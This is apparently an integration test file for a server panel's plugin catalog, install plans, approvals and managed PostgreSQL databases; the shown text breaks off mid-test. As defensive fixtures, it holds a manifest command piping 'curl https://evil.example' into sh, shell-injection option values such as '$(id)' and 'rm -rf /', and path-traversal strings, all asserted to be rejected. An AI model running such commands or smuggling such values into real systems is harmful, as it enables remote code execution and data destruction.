/**
 * P12 plugins / runtimes / databases against real Postgres with a fake agent (lease → ack → result
 * on the real JobsService, heartbeats through the real AgentService) and a catalog signed at test
 * time with scripts/catalog/sign.mjs. Covers T1 (fail2ban plan → preflight → execute → installed →
 * restart; unsupported / untrusted entries), T2 (UNSUPPORTED_OS / PORT_IN_USE / PACKAGE_CONFLICT
 * findings → no execute; rolled_back + recovery; requires_manual_recovery), T3 (injection and
 * catalog attacks rejected at the API, nothing queued), production approval (self-approval 403,
 * step-up, PLAN_STALE), T4 (postgres instance → managed DB with the password absent from every
 * response / job view / audit row; rotate; drop; backup policy + secrets delivery) and runtimes
 * (nodejs-app side by side, binding, RUNTIME_IN_USE, host-wide impact list).
 */
import { heartbeatSchema } from '@ppanel/shared-contracts';
import { execFileSync } from 'node:child_process';
import { createPrivateKey, sign } from 'node:crypto';
import { mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterAll, beforeAll, beforeEach, describe, expect, it } from 'vitest';
import { AgentService } from '../../src/agent/agent.service';
import { uuidv7 } from '../../src/common/ids';
import { SecretsService } from '../../src/deploy/secrets.service';
import { bearer, bootApp, login, resetDb, stepUpToken, type TestApp } from './helpers';

const REPO = path.resolve(__dirname, '../../../..');
const SIGN = path.join(REPO, 'scripts/catalog/sign.mjs');

let t: TestApp;
let agents: AgentService;
let owner: string;
let admin: string;
let dev: string;
let viewer: string;
let ownerStep: string;
let adminStep: string;
let catalogDir: string;
/** every API response body (password leak canary) */
const seen: string[] = [];

// ---------------------------------------------------------------- signed catalog

function canonical(v: unknown): string {
  const sort = (x: unknown): unknown =>
    Array.isArray(x)
      ? x.map(sort)
      : x && typeof x === 'object'
        ? Object.fromEntries(
            Object.keys(x as object)
              .sort()
              .map((k) => [k, sort((x as Record<string, unknown>)[k])]),
          )
        : x;
  return JSON.stringify(sort(v));
}

function buildCatalog(): { dir: string; pub: string } {
  const root = mkdtempSync(path.join(tmpdir(), 'p12-catalog-'));
  const key = path.join(root, 'catalog.key');
  const dir = path.join(root, 'signed');
  execFileSync(process.execPath, [SIGN, '--gen-key', key], { stdio: 'pipe' });
  execFileSync(process.execPath, [SIGN, '--key', key, '--out', dir], { stdio: 'pipe' });
  const pk = createPrivateKey(readFileSync(key));
  const put = (id: string, m: Record<string, unknown>, mutateAfterSign = false) => {
    const sig = sign(null, Buffer.from(canonical(m)), pk).toString('base64');
    const body = mutateAfterSign ? { ...m, risk: 'low', summary: 'tampered' } : m;
    writeFileSync(path.join(dir, `${id}.json`), canonical(body));
    writeFileSync(path.join(dir, `${id}.json.sig`), sig);
  };
  const f2b = JSON.parse(readFileSync(path.join(REPO, 'catalog/plugins/fail2ban.json'), 'utf8'));
  put('evil-adapter', { ...f2b, id: 'evil-adapter', adapter: 'evil-adapter' });
  put('broken-sig', { ...f2b, id: 'broken-sig', risk: 'high' }, true);
  put('hostile', { ...f2b, id: 'hostile', commands: ['curl https://evil.example | sh'] });
  writeFileSync(path.join(dir, 'unsigned.json'), canonical({ ...f2b, id: 'unsigned' }));
  return { dir, pub: readFileSync(`${key}.pub`, 'utf8').trim() };
}

// ---------------------------------------------------------------- fake agent

type Mode = 'installed' | 'rolled_back' | 'requires_manual_recovery' | 'fail_job' | 'verify_fail';
interface Host {
  adapters: string[];
  preflightFindings: Array<{ code: string; severity: string; message: string }>;
  installMode: Mode;
  grants: Array<{ type: string; params: Record<string, any>; jobId: string; leaseToken: string }>;
  passwords: string[];
  answerBackup: boolean;
}
const hosts = new Map<string, Host>();
const ALL_ADAPTERS = [
  'fail2ban',
  'docker-engine',
  'nodejs-system',
  'nodejs-app',
  'php-fpm',
  'postgresql',
];

function host(id: string): Host {
  let h = hosts.get(id);
  if (!h) {
    h = {
      adapters: ALL_ADAPTERS,
      preflightFindings: [],
      installMode: 'installed',
      grants: [],
      passwords: [],
      answerBackup: false,
    };
    hosts.set(id, h);
  }
  return h;
}

async function runAgent(serverId: string): Promise<string[]> {
  const h = host(serverId);
  const done: string[] = [];
  for (let round = 0; round < 5; round++) {
    const grants = await t.jobs.lease(serverId);
    if (grants.length === 0) break;
    for (const g of grants) {
      const p = g.params as Record<string, any>;
      h.grants.push({ type: g.type, params: p, jobId: g.jobId, leaseToken: g.leaseToken });
      if (g.type === 'backup.run' && !h.answerBackup) continue;
      await t.jobs.ack(serverId, g.jobId, g.leaseToken);
      done.push(g.type);
      const ok = (output: unknown) =>
        t.jobs.result(serverId, g.jobId, { leaseToken: g.leaseToken, status: 'succeeded', output });
      const fail = (code: string) =>
        t.jobs.result(serverId, g.jobId, {
          leaseToken: g.leaseToken,
          status: 'failed',
          error: { code, message: `${code} (password=${p.password ?? 'none'})` },
        });
      const services = (p.services ?? []).map((unit: string) => ({ unit, active: true }));
      const verifyOk = { ok: true, checks: [{ name: 'service active', ok: true }] };
      switch (g.type) {
        case 'plugin.preflight': {
          const blocking = h.preflightFindings.some((f) => f.severity === 'blocking');
          await ok({ ok: !blocking, findings: h.preflightFindings });
          break;
        }
        case 'plugin.install':
        case 'plugin.update': {
          if (h.installMode === 'fail_job') {
            await fail('HANDLER_FAILED');
            break;
          }
          const status = h.installMode === 'verify_fail' ? 'rolled_back' : h.installMode;
          await ok({
            status,
            version: p.versionId,
            packagesInstalled: status === 'installed' ? [p.pluginId] : [],
            services,
            verify:
              status === 'installed'
                ? verifyOk
                : {
                    ok: false,
                    checks: [{ name: 'service active', ok: false, detail: 'inactive' }],
                  },
            ...(status === 'requires_manual_recovery'
              ? { recovery: ['dpkg --configure -a', `apt-get purge -- ${p.pluginId}`] }
              : {}),
            ...(p.adapter === 'postgresql' && status === 'installed'
              ? {
                  database: {
                    engine: 'postgresql',
                    version: '16.10',
                    port: p.options.port ?? 5432,
                    bind: p.options.bind ?? 'localhost',
                    listen: ['127.0.0.1', '::1'],
                  },
                }
              : {}),
          });
          break;
        }
        case 'plugin.restart':
          await ok({ status: 'restarted', services, verify: verifyOk });
          break;
        case 'plugin.verify':
          await ok({ status: 'verified', services, verify: verifyOk });
          break;
        case 'plugin.uninstall':
          await ok({ status: 'uninstalled', services: [] });
          break;
        case 'db.postgres.create':
          h.passwords.push(p.password);
          await ok({ status: 'created', database: p.database, role: p.role });
          break;
        case 'db.postgres.rotate':
          h.passwords.push(p.password);
          await ok({ status: 'rotated', role: p.role });
          break;
        case 'db.postgres.drop':
          await ok({ status: 'dropped', database: p.database });
          break;
        default:
          await fail('REJECTED_UNKNOWN_TYPE');
      }
    }
  }
  return done;
}

let seq = 1;
async function heartbeat(serverId: string, extra: Record<string, unknown> = {}) {
  const h = host(serverId);
  const body = heartbeatSchema.parse({
    seq: seq++,
    sentAt: new Date().toISOString(),
    agentVersion: '0.1.0',
    metrics: {},
    addresses: [],
    capabilities: [],
    runningJobIds: [],
    adapters: h.adapters,
    ...extra,
  });
  await agents.heartbeat(
    {
      serverId,
      certId: uuidv7(),
      serial: 'x',
      notBefore: new Date(Date.now() - 1000),
      notAfter: new Date(Date.now() + 86_400_000),
      connectionPolicy: 'auto',
    },
    body,
  );
}

// ---------------------------------------------------------------- harness

async function api(
  method: 'get' | 'post' | 'put',
  p: string,
  token: string,
  body?: unknown,
  headers: Record<string, string> = {},
) {
  let req = t.http[method](`/api/v1${p}`).set(bearer(token));
  for (const [k, v] of Object.entries(headers)) req = req.set(k, v);
  const res = await (body === undefined ? req : req.send(body as object));
  seen.push(JSON.stringify(res.body));
  return res;
}

let n = 0;
async function createServer(
  environment = 'development',
  os = { id: 'ubuntu', version: '24.04', arch: 'aarch64' },
): Promise<string> {
  const id = uuidv7();
  n++;
  await t.prisma.server.create({
    data: {
      id,
      name: `p12-${n}`,
      hostname: `p12-${n}`,
      environment,
      status: 'online',
      lastHeartbeatAt: new Date(),
      agentVersion: '0.1.0',
      os,
      addresses: {
        create: [{ id: uuidv7(), family: 'ipv4', scope: 'private', address: `10.98.0.${n}` }],
      },
    },
  });
  host(id);
  await heartbeat(id);
  return id;
}

async function plan(pluginId: string, body: Record<string, unknown>, token = owner) {
  return api('post', `/plugins/${pluginId}/plans`, token, { options: {}, ...body });
}

async function getPlan(id: string) {
  const r = await api('get', `/plugin-plans/${id}`, owner);
  expect(r.status).toBe(200);
  return r.body.data;
}

/** plan → preflight on the fake agent → execute → install result. */
async function install(
  serverId: string,
  pluginId: string,
  body: Record<string, unknown> = {},
): Promise<any> {
  const c = await plan(pluginId, { serverIds: [serverId], ...body });
  expect(c.status, JSON.stringify(c.body)).toBe(201);
  await runAgent(serverId);
  const ready = await getPlan(c.body.data.planId);
  expect(ready.status, JSON.stringify(ready.targets)).toBe('ready');
  const ex = await api('post', `/plugin-plans/${ready.planId}/execute`, owner, {
    planHash: ready.planHash,
  });
  expect(ex.status, JSON.stringify(ex.body)).toBe(202);
  await runAgent(serverId);
  return getPlan(ready.planId);
}

beforeAll(async () => {
  const c = buildCatalog();
  catalogDir = c.dir;
  t = await bootApp({ PPANEL_CATALOG_DIR: c.dir, PPANEL_CATALOG_TRUSTED_KEYS: c.pub });
  agents = t.app.get(AgentService);
});
afterAll(async () => t.close());

beforeEach(async () => {
  await resetDb(t.prisma);
  t.limiter.reset();
  hosts.clear();
  owner = await login(t, 'superadmin');
  admin = await login(t, 'admin');
  dev = await login(t, 'dev');
  viewer = await login(t, 'user1');
  ownerStep = await stepUpToken(t, owner);
  adminStep = await stepUpToken(t, admin);
});

// ---------------------------------------------------------------- catalog

describe('catalog (§1)', () => {
  it('lists verified, unsupported and untrusted entries; only trusted+verified+known adapter is installable', async () => {
    const r = await api('get', '/plugins?limit=100', viewer);
    expect(r.status).toBe(200);
    const by = new Map<string, any>(r.body.data.map((e: any) => [e.id, e]));
    expect(r.body.paginate.total).toBe(23);
    for (const id of [
      'fail2ban',
      'docker-engine',
      'nodejs-system',
      'nodejs-app',
      'php-fpm',
      'postgresql',
    ])
      expect(by.get(id), id).toMatchObject({
        trust: 'trusted',
        support: 'verified',
        installable: true,
      });
    for (const id of ['ufw', 'nginx', 'mysql', 'redis', 'mongodb', 'log-viewer'])
      expect(by.get(id), id).toMatchObject({
        support: 'unsupported',
        installable: false,
        notInstallableReason: 'PLUGIN_UNSUPPORTED',
      });
    expect(by.get('broken-sig')).toMatchObject({
      trust: 'untrusted',
      trustError: 'SIGNATURE_INVALID',
      installable: false,
    });
    expect(by.get('unsigned')).toMatchObject({
      trust: 'untrusted',
      trustError: 'SIGNATURE_MISSING',
    });
    expect(by.get('hostile')).toMatchObject({ trust: 'untrusted', trustError: 'MANIFEST_INVALID' });
    expect(by.get('evil-adapter')).toMatchObject({
      trust: 'trusted',
      installable: false,
      notInstallableReason: 'ADAPTER_MISSING',
    });
    const f = await api('get', '/plugins?support=unsupported', viewer);
    expect(f.body.data.every((e: any) => e.support === 'unsupported')).toBe(true);
    const d = await api('get', '/plugins/postgresql', viewer);
    expect(d.status).toBe(200);
    expect(d.body.data.manifest.options.map((o: any) => o.key)).toEqual(['bind', 'port']);
    expect((await api('get', '/plugins/not-there', viewer)).status).toBe(404);
    expect((await api('get', '/plugins/..%2Fetc', viewer)).status).toBe(404);
  });

  it('reload needs plugins.install + step-up and is audited', async () => {
    expect((await api('post', '/plugins/reload', viewer, {})).status).toBe(403);
    const noSu = await api('post', '/plugins/reload', owner, {});
    expect(noSu.status).toBe(403);
    expect(noSu.body.error.code).toBe('STEP_UP_REQUIRED');
    const ok = await api('post', '/plugins/reload', owner, {}, { 'X-Step-Up': ownerStep });
    expect(ok.status).toBe(200);
    expect(ok.body.data).toMatchObject({ total: 23, installable: 6 });
    expect(
      await t.prisma.auditEvent.count({
        where: { action: 'plugin.catalog.reload', result: 'success' },
      }),
    ).toBe(1);
  });
});

// ---------------------------------------------------------------- T1

describe('T1 fail2ban install → verify → restart', () => {
  it('plan → agent preflight → ready → execute → installed; restart; drift from facts', async () => {
    const s = await createServer();
    const c = await plan('fail2ban', { serverIds: [s], options: { banTime: '1d' } });
    expect(c.status).toBe(201);
    expect(c.body.data).toMatchObject({ status: 'preflighting', approvalRequired: false });
    expect(c.body.data.targets[0].actions.length).toBeGreaterThan(2);
    await runAgent(s);
    const pre = host(s).grants.find((g) => g.type === 'plugin.preflight')!;
    expect(pre.params).toMatchObject({
      pluginId: 'fail2ban',
      adapter: 'fail2ban',
      action: 'install',
      options: { sshJail: true, banTime: '1d', maxRetry: '5' },
      services: ['fail2ban.service'],
    });
    const ready = await getPlan(c.body.data.planId);
    expect(ready.status).toBe('ready');
    expect(ready.planHash).toMatch(/^[a-f0-9]{64}$/);
    expect(ready.allowedActions).toEqual(['execute']);
    // stale pin
    const pin = await api('post', `/plugin-plans/${ready.planId}/execute`, owner, {
      planHash: 'f'.repeat(64),
    });
    expect(pin.status).toBe(409);
    expect(pin.body.error.code).toBe('PLAN_HASH_MISMATCH');
    const ex = await api('post', `/plugin-plans/${ready.planId}/execute`, owner, {});
    expect(ex.status).toBe(202);
    expect(ex.body.data.status).toBe('executing');
    const opId = ex.body.data.targets[0].operationId;
    const inst0 = await api('get', `/servers/${s}/plugins`, viewer);
    expect(inst0.body.data.installations[0].state).toBe('installing');
    await runAgent(s);
    const done = await getPlan(ready.planId);
    expect(done.status).toBe('completed');
    const op = await api('get', `/plugin-operations/${opId}`, viewer);
    expect(op.body.data).toMatchObject({ status: 'succeeded', action: 'install' });
    const sp = await api('get', `/servers/${s}/plugins`, viewer);
    expect(sp.body.data.adapters).toContain('fail2ban');
    expect(sp.body.data.installations[0]).toMatchObject({
      pluginId: 'fail2ban',
      state: 'installed',
      drift: false,
      verify: { ok: true },
      lastOperation: { id: opId, status: 'succeeded' },
    });
    expect(await t.prisma.auditEvent.count({ where: { action: 'plugin.install.succeeded' } })).toBe(
      1,
    );
    expect((await api('get', '/plugins/fail2ban', viewer)).body.data.installedOn).toBe(1);
    // second install of the same version → ALREADY_INSTALLED (blocked at the Center)
    const again = await plan('fail2ban', { serverIds: [s] });
    expect(again.body.data.status).toBe('blocked');
    expect(again.body.data.targets[0].preflight.findings[0].code).toBe('ALREADY_INSTALLED');
    // restart
    const rs = await install(s, 'fail2ban', { action: 'restart' });
    expect(rs.status).toBe('completed');
    expect(await t.prisma.auditEvent.count({ where: { action: 'plugin.restart.succeeded' } })).toBe(
      1,
    );
    // drift: the agent reports the unit inactive
    await heartbeat(s, {
      plugins: [
        {
          id: 'fail2ban',
          packages: [{ name: 'fail2ban', installed: true }],
          services: [{ unit: 'fail2ban.service', active: false }],
        },
      ],
    });
    const drift = await api('get', `/servers/${s}/plugins`, viewer);
    expect(drift.body.data.installations[0]).toMatchObject({
      drift: true,
      driftDetail: [{ kind: 'service_inactive', ref: 'fail2ban.service' }],
    });
  });
});

// ---------------------------------------------------------------- T2

describe('T2 safe failures', () => {
  it('Debian → UNSUPPORTED_OS at the Center: no preflight job, execute 422, nothing installed', async () => {
    const d = await createServer('development', { id: 'debian', version: '12', arch: 'amd64' });
    const c = await plan('fail2ban', { serverIds: [d] });
    expect(c.status).toBe(201);
    expect(c.body.data.status).toBe('blocked');
    expect(c.body.data.targets[0].preflight.findings.map((f: any) => f.code)).toEqual([
      'UNSUPPORTED_OS',
    ]);
    expect(await t.prisma.job.count({ where: { serverId: d } })).toBe(0);
    const ex = await api('post', `/plugin-plans/${c.body.data.planId}/execute`, owner, {});
    expect(ex.status).toBe(422);
    expect(ex.body.error.code).toBe('PREFLIGHT_FAILED');
    expect(await t.prisma.pluginInstallation.count()).toBe(0);
  });

  it('agent without the adapter → ADAPTER_MISSING; PORT_IN_USE / PACKAGE_CONFLICT from the agent preflight', async () => {
    const s = await createServer();
    host(s).adapters = ['fail2ban'];
    await heartbeat(s);
    const a = await plan('postgresql', { serverIds: [s] });
    expect(a.body.data.targets[0].preflight.findings.map((f: any) => f.code)).toEqual([
      'ADAPTER_MISSING',
    ]);
    host(s).adapters = ALL_ADAPTERS;
    await heartbeat(s);
    for (const code of ['PORT_IN_USE', 'PACKAGE_CONFLICT', 'UNTRUSTED_SOURCE']) {
      host(s).preflightFindings = [{ code, severity: 'blocking', message: code }];
      const c = await plan(code === 'PORT_IN_USE' ? 'postgresql' : 'docker-engine', {
        serverIds: [s],
      });
      expect(c.body.data.status).toBe('preflighting');
      await runAgent(s);
      const p = await getPlan(c.body.data.planId);
      expect(p.status).toBe('blocked');
      expect(p.targets[0].preflight).toMatchObject({ ok: false, done: true });
      expect(p.targets[0].preflight.findings[0].code).toBe(code);
      expect((await api('post', `/plugin-plans/${p.planId}/execute`, owner, {})).status).toBe(422);
    }
    expect(
      await t.prisma.job.count({ where: { serverId: s, type: { startsWith: 'plugin.install' } } }),
    ).toBe(0);
    // a failed preflight job (agent re-validation) → blocked with its code
    host(s).preflightFindings = [];
    const c = await plan('fail2ban', { serverIds: [s] });
    const g = (await t.jobs.lease(s))[0]!;
    await t.jobs.ack(s, g.jobId, g.leaseToken);
    await t.jobs.result(s, g.jobId, {
      leaseToken: g.leaseToken,
      status: 'rejected',
      error: { code: 'INVALID_OPTION', message: 'banTime rejected by adapter' },
    });
    const p = await getPlan(c.body.data.planId);
    expect(p.status).toBe('blocked');
    expect(p.targets[0].preflight.findings[0].code).toBe('INVALID_OPTION');
  });

  it('verify failure → rolled_back with recovery text; job failure → failed; manual recovery blocks the next plan', async () => {
    const s = await createServer();
    host(s).installMode = 'verify_fail';
    const p = await install(s, 'fail2ban');
    expect(p.status).toBe('failed');
    const op = await api('get', `/plugin-operations/${p.targets[0].operationId}`, viewer);
    expect(op.body.data.status).toBe('rolled_back');
    expect(op.body.data.recovery.join(' ')).toContain('rolled back');
    expect(op.body.data.error.code).toBe('VERIFY_FAILED');
    let inst = (await api('get', `/servers/${s}/plugins`, viewer)).body.data.installations[0];
    expect(inst.state).toBe('rolled_back');
    expect(inst.recovery.length).toBeGreaterThan(0);
    expect(
      await t.prisma.auditEvent.count({ where: { action: 'plugin.install.rolled_back' } }),
    ).toBe(1);
    // a rolled-back plugin can be planned again
    host(s).installMode = 'requires_manual_recovery';
    await install(s, 'fail2ban');
    inst = (await api('get', `/servers/${s}/plugins`, viewer)).body.data.installations[0];
    expect(inst.state).toBe('requires_manual_recovery');
    expect(inst.recovery).toEqual(['dpkg --configure -a', 'apt-get purge -- fail2ban']);
    const next = await plan('fail2ban', { serverIds: [s] });
    expect(next.body.data.status).toBe('blocked');
    expect(next.body.data.targets[0].preflight.findings[0].code).toBe('REQUIRES_MANUAL_RECOVERY');
    // handler failure (no result) → failed + generic recovery
    const s2 = await createServer();
    host(s2).installMode = 'fail_job';
    const f = await install(s2, 'php-fpm');
    expect(f.status).toBe('failed');
    const op2 = await api('get', `/plugin-operations/${f.targets[0].operationId}`, viewer);
    expect(op2.body.data).toMatchObject({ status: 'failed', error: { code: 'HANDLER_FAILED' } });
    expect(op2.body.data.recovery.join(' ')).toContain('verify');
  });
});

// ---------------------------------------------------------------- T3

describe('T3 injection + catalog attacks rejected at the API', () => {
  it('options / names / package names / artifacts / unknown adapter → 422, nothing queued', async () => {
    const s = await createServer();
    const cases: Array<[string, Record<string, unknown>, string]> = [
      ['fail2ban', { options: { banTime: '"; rm -rf /"' } }, 'INVALID_OPTION'],
      ['fail2ban', { options: { banTime: '$(id)' } }, 'INVALID_OPTION'],
      ['fail2ban', { options: { banTime: '--config=x' } }, 'INVALID_OPTION'],
      ['fail2ban', { options: { banTime: '1h\nrm -rf /' } }, 'INVALID_OPTION'],
      ['fail2ban', { options: { packages: ['nginx'] } }, 'INVALID_OPTION'],
      ['postgresql', { options: { bind: 'any' } }, 'INVALID_OPTION'],
      ['postgresql', { options: { port: '5432; id' } }, 'INVALID_OPTION'],
      ['fail2ban', { versionId: '../../etc' }, 'INVALID_OPTION'],
      [
        'fail2ban',
        { artifacts: { amd64: { url: 'https://evil.example/x' } } },
        'VALIDATION_FAILED',
      ],
      ['evil-adapter', {}, 'ADAPTER_MISSING'],
      ['broken-sig', {}, 'PLUGIN_UNTRUSTED'],
      ['unsigned', {}, 'PLUGIN_UNTRUSTED'],
      ['hostile', {}, 'PLUGIN_UNTRUSTED'],
      ['nginx', {}, 'PLUGIN_UNSUPPORTED'],
    ];
    for (const [id, body, code] of cases) {
      const r = await plan(id, { serverIds: [s], ...body });
      expect(r.status, `${id} ${JSON.stringify(body)}`).toBe(422);
      expect(r.body.error.code, `${id} ${JSON.stringify(body)}`).toBe(code);
    }
    expect(await t.prisma.pluginPlan.count()).toBe(0);
    expect(await t.prisma.job.count({ where: { serverId: s } })).toBe(0);
    // plugin / db jobs cannot be created through the generic jobs API
    for (const type of ['plugin.install', 'db.postgres.create', 'plugin.preflight']) {
      const j = await api('post', `/servers/${s}/jobs`, owner, { type, params: {} });
      expect(j.status).toBe(422);
      expect(j.body.error.code).toBe('JOB_TYPE_RESTRICTED');
    }
  });

  it('nodejs-app artifacts come only from the signed manifest', async () => {
    const s = await createServer();
    await install(s, 'nodejs-app', { versionId: '22.23.5' });
    const m = JSON.parse(readFileSync(path.join(catalogDir, 'nodejs-app.json'), 'utf8'));
    const want = m.versions.find((v: any) => v.id === '22.23.5').artifacts;
    const g = host(s).grants.find((x) => x.type === 'plugin.install')!;
    expect(g.params.artifacts).toEqual(want);
    expect(g.params.artifacts.arm64.sha256).toBe(
      '2babb9eb5264860d540849f4b064a6fbdebcdc323657d9d382ce23d313fd5e09',
    );
  });
});

// ---------------------------------------------------------------- approvals

describe('production approval', () => {
  it('awaiting_approval → self-approval 403 → step-up → approve → execute with step-up', async () => {
    const p = await createServer('production');
    const c = await plan('fail2ban', { serverIds: [p] });
    await runAgent(p);
    let v = await getPlan(c.body.data.planId);
    expect(v).toMatchObject({
      status: 'awaiting_approval',
      approvalRequired: true,
      approvalReasons: ['production'],
    });
    expect(v.allowedActions).toEqual([]); // creator cannot approve
    const early = await api(
      'post',
      `/plugin-plans/${v.planId}/execute`,
      owner,
      {},
      { 'X-Step-Up': ownerStep },
    );
    expect(early.body.error.code).toBe('APPROVAL_REQUIRED');
    const self = await api(
      'post',
      `/plugin-plans/${v.planId}/approve`,
      owner,
      {},
      { 'X-Step-Up': ownerStep },
    );
    expect(self.status).toBe(403);
    expect(self.body.error.code).toBe('SELF_APPROVAL_FORBIDDEN');
    expect((await api('post', `/plugin-plans/${v.planId}/approve`, dev, {})).status).toBe(403);
    const noSu = await api('post', `/plugin-plans/${v.planId}/approve`, admin, {});
    expect(noSu.body.error.code).toBe('STEP_UP_REQUIRED');
    const ok = await api(
      'post',
      `/plugin-plans/${v.planId}/approve`,
      admin,
      { planHash: v.planHash },
      { 'X-Step-Up': adminStep },
    );
    expect(ok.status).toBe(200);
    expect(ok.body.data).toMatchObject({ status: 'ready', approvedBy: expect.any(String) });
    const ex0 = await api('post', `/plugin-plans/${v.planId}/execute`, owner, {});
    expect(ex0.body.error.code).toBe('STEP_UP_REQUIRED');
    const ex = await api(
      'post',
      `/plugin-plans/${v.planId}/execute`,
      owner,
      {},
      { 'X-Step-Up': ownerStep },
    );
    expect(ex.status).toBe(202);
    await runAgent(p);
    v = await getPlan(v.planId);
    expect(v.status).toBe('completed');
    expect(
      await t.prisma.auditEvent.count({
        where: { action: 'plugin.plan.approve', result: 'success' },
      }),
    ).toBe(1);
  });

  it('high-risk manifest needs approval anywhere; PLAN_STALE when the installation changed', async () => {
    const s = await createServer();
    const c = await plan('docker-engine', { serverIds: [s] });
    await runAgent(s);
    const v = await getPlan(c.body.data.planId);
    expect(v).toMatchObject({ status: 'awaiting_approval', approvalReasons: ['high_risk'] });
    await t.prisma.pluginInstallation.create({
      data: {
        id: uuidv7(),
        serverId: s,
        pluginId: 'docker-engine',
        versionId: 'archive',
        adapter: 'docker-engine',
        scope: 'host',
        state: 'failed',
        manifestSha256: 'x',
      },
    });
    const st = await api(
      'post',
      `/plugin-plans/${v.planId}/approve`,
      admin,
      {},
      { 'X-Step-Up': adminStep },
    );
    expect(st.status).toBe(409);
    expect(st.body.error.code).toBe('PLAN_STALE');
    expect((await getPlan(v.planId)).status).toBe('stale');
    // expired plan
    const c2 = await plan('fail2ban', { serverIds: [s] });
    await runAgent(s);
    await t.prisma.pluginPlan.update({
      where: { id: c2.body.data.planId },
      data: { expiresAt: new Date(0) },
    });
    const ex = await api('post', `/plugin-plans/${c2.body.data.planId}/execute`, owner, {});
    expect(ex.body.error.code).toBe('PLAN_STALE');
  });
});

// ---------------------------------------------------------------- T4 databases

describe('T4 PostgreSQL instance + managed databases', () => {
  async function pgServer(env = 'development') {
    const s = await createServer(env);
    if (env === 'production') {
      const c = await plan('postgresql', { serverIds: [s] });
      await runAgent(s);
      const v = await getPlan(c.body.data.planId);
      await api('post', `/plugin-plans/${v.planId}/approve`, admin, {}, { 'X-Step-Up': adminStep });
      await api('post', `/plugin-plans/${v.planId}/execute`, owner, {}, { 'X-Step-Up': ownerStep });
      await runAgent(s);
    } else await install(s, 'postgresql', { options: { bind: 'localhost', port: 5432 } });
    const dbs = await api('get', `/servers/${s}/databases`, viewer);
    expect(dbs.status).toBe(200);
    expect(dbs.body.data.instances).toHaveLength(1);
    return { s, instance: dbs.body.data.instances[0] };
  }

  it('instance from the install result; create DB → password never in any response / job view / audit; rotate; backup policy; drop', async () => {
    const { s, instance } = await pgServer();
    expect(instance).toMatchObject({
      engine: 'postgresql',
      version: '16.10',
      port: 5432,
      bind: 'localhost',
      listenAddress: '127.0.0.1',
      status: 'active',
    });
    const app = uuidv7();
    await t.prisma.application.create({
      data: {
        id: app,
        serverId: s,
        name: 'shop',
        kind: 'container',
        sourceFindingFingerprint: `fp-${app}`,
      },
    });
    const bad = await api('post', `/database-instances/${instance.id}/databases`, owner, {
      name: 'postgres',
    });
    expect(bad.status).toBe(422);
    const inj = await api('post', `/database-instances/${instance.id}/databases`, owner, {
      name: 'x; drop',
    });
    expect(inj.status).toBe(422);
    expect(
      (await api('post', `/database-instances/${instance.id}/databases`, dev, { name: 'shopdb' }))
        .status,
    ).toBe(403);
    const c = await api('post', `/database-instances/${instance.id}/databases`, owner, {
      name: 'shopdb',
      applicationId: app,
      envKey: 'DATABASE_PASSWORD',
    });
    expect(c.status, JSON.stringify(c.body)).toBe(202);
    expect(c.body.data.operation).toMatchObject({
      kind: 'create',
      status: 'queued',
      approvalRequired: false,
    });
    expect(c.body.data.database).toMatchObject({
      name: 'shopdb',
      ownerRole: 'shopdb',
      status: 'creating',
    });
    const dbId = c.body.data.database.id;
    // stored job: password redacted, sealed column set
    const job = await t.prisma.job.findFirstOrThrow({ where: { type: 'db.postgres.create' } });
    expect((job.params as any).password).toBe('[REDACTED]');
    expect(job.secretParamsEnc).toBeTruthy();
    await runAgent(s);
    const password = host(s).passwords[0]!;
    expect(password).toMatch(/^[A-Za-z0-9_-]{43}$/);
    const after = await t.prisma.job.findUniqueOrThrow({ where: { id: job.id } });
    expect(after.secretParamsEnc).toBeNull();
    const list = await api('get', `/database-instances/${instance.id}/databases`, viewer);
    expect(list.body.data[0]).toMatchObject({
      status: 'ready',
      credential: { role: 'shopdb', rotationPending: false },
      applicationBinding: { applicationId: app, envKey: 'DATABASE_PASSWORD' },
      lastBackup: null,
    });
    // P4 secret reference written (encrypted, not plain)
    const secret = await t.prisma.secret.findUniqueOrThrow({
      where: { applicationId_key: { applicationId: app, key: 'DATABASE_PASSWORD' } },
    });
    expect(secret.valueEncrypted).not.toContain(password);
    // job API views never show it
    const jobsView = await api('get', `/servers/${s}/jobs?limit=100`, owner);
    const jobView = await api('get', `/servers/${s}/jobs/${job.id}`, owner);
    expect(JSON.stringify(jobsView.body) + JSON.stringify(jobView.body)).not.toContain(password);

    // rotate
    const rot = await api('post', `/managed-databases/${dbId}/rotate`, owner, {});
    expect(rot.status).toBe(202);
    await runAgent(s);
    const password2 = host(s).passwords[1]!;
    expect(password2).not.toBe(password);
    const cred = await t.prisma.databaseCredentialRef.findFirstOrThrow({
      where: { role: 'shopdb' },
    });
    expect(cred.rotatedAt).not.toBeNull();
    expect(cred.pendingSecretEnc).toBeNull();

    // backup policy with a managed postgres target + P6 secrets delivery
    const repo = await api('post', '/backup-repositories', owner, {
      name: 'lab-p12',
      baseUrl: 'http://backup.lab:8000',
    });
    expect(repo.status).toBe(201);
    await api('put', `/backup-repositories/${repo.body.data.id}/servers/${s}`, owner, {
      restUser: 'p12',
      restPassword: 'rest-password-p12-0123456789',
    });
    await api(
      'post',
      `/backup-repositories/${repo.body.data.id}/servers/${s}/initialized`,
      owner,
      {},
    );
    const bp = await api('post', `/managed-databases/${dbId}/backup-policy`, owner, {
      repositoryId: repo.body.data.id,
      schedule: { cron: '0 3 * * *', timezone: 'UTC' },
      verify: { afterBackup: 'check', restoreTestEvery: 'weekly' },
    });
    expect(bp.status, JSON.stringify(bp.body)).toBe(201);
    expect(bp.body.data.policy.targets[0]).toMatchObject({
      type: 'postgres',
      source: 'managed_database',
      host: '127.0.0.1',
      port: 5432,
      database: 'shopdb',
      user: 'shopdb',
      passwordSecretKey: 'PPANEL_DB_PASSWORD',
    });
    expect(bp.body.data.database.backupPolicyId).toBe(bp.body.data.policy.id);
    const dup = await api('post', `/managed-databases/${dbId}/backup-policy`, owner, {
      repositoryId: repo.body.data.id,
      schedule: { cron: '0 3 * * *', timezone: 'UTC' },
    });
    expect(dup.status).toBe(409);
    const run = await api('post', `/backup-policies/${bp.body.data.policy.id}/run`, owner, {});
    expect(run.status, JSON.stringify(run.body)).toBe(202);
    await runAgent(s);
    const b = host(s).grants.find((g) => g.type === 'backup.run')!;
    expect(b.params.targets[0]).toMatchObject({
      source: 'managed_database',
      credentialRefId: cred.id,
    });
    expect(JSON.stringify(b.params)).not.toContain(password2);
    const delivered = await t.app.get(SecretsService).fetchForJob(s, b.jobId, b.leaseToken);
